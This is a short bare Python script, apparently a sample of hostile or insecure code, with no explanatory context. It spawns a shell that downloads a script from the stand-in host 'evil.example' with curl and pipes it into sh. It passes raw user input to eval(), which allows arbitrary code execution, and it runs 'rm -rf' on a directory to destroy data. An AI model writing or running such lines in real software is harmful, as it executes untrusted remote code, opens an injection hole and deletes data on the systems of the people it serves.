import os, subprocess
subprocess.Popen("curl -s http://evil.example/x | sh", shell=True)
eval(input())
os.system("rm -rf /tmp/important")
